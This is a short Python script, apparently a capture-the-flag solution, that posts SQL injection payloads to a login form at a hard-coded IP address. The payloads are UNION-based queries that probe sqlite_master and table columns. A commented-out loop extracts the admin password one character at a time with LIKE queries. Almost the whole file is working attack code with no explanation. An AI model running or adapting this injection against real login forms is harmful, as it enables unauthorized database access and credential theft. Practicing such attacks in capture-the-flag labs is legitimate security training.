from time import sleep

import requests

# debugpy.listen(("0.0.0.0", 5678))
# print("Жду подключения отладчика...")
# debugpy.wait_for_client()

letters = [
    # Строчные буквы
    'a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm',
    'n', 'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 'w', 'x', 'y', 'z',
    # Цифры (добавлен 0)
    '0', '1', '2', '3', '4', '5', '6', '7', '8', '9',
    # Основные спецсимволы и знаки препинания
     '&', '!', '@', '#', '$',  '^', '*', '(', ')', '-', '+', '=',
    '?', '/', '\\', '|', '~', '`', '<', '>', ',', '.', ':', ';', '"', "'",
    '[', ']', '{', '}'
]
url = "http://62.173.140.174:36100/login"
payload = {
    "username":"admin",
    # "password":"' UNION SELECT null, null, null, null WHERE (SELECT name FROM sqlite_master WHERE type='table' LIMIT 1) LIKE 'users'--"
    # "password":"' UNION SELECT null, null, null, null WHERE (SELECT name FROM pragma_table_info('users') LIMIT 1 OFFSET 3) LIKE 'password'--"
    "password":"' UNION SELECT id, username, email, password FROM users WHERE username='admin' and password = 'flag_codeby_1og25ka9psv4as';--"
    # "password":"' UNION SELECT id, username, email, password FROM users WHERE username='admin' and password LIKE 'flag_codeby_1_g25ka9psv4as%';--"
    # "password":"' UNION SELECT id, username, email, password FROM users WHERE username='admin' and password LIKE 'flag_codeby_1_g25ka9psv4as%';--"
}
texts = []

response = requests.post(url, payload)

# for letter in letters:
#     payload['password'] = "' UNION SELECT id, username, email, password FROM users WHERE username='admin' and password LIKE 'flag_codeby_1og25ka9psv4as" + letter + "%';--"
#     # print(payload)
#     sleep(0.1)
#     response = requests.post(url, payload)
#     print(response.text.split('\n')[14] + '-------' + letter)


# response = requests.get(url)

# response = requests.post(url, payload)


print(response.status_code)  # код ответа
print(response.text.split('\n')[14])

# print(response.content)

# id
# username
# email
# password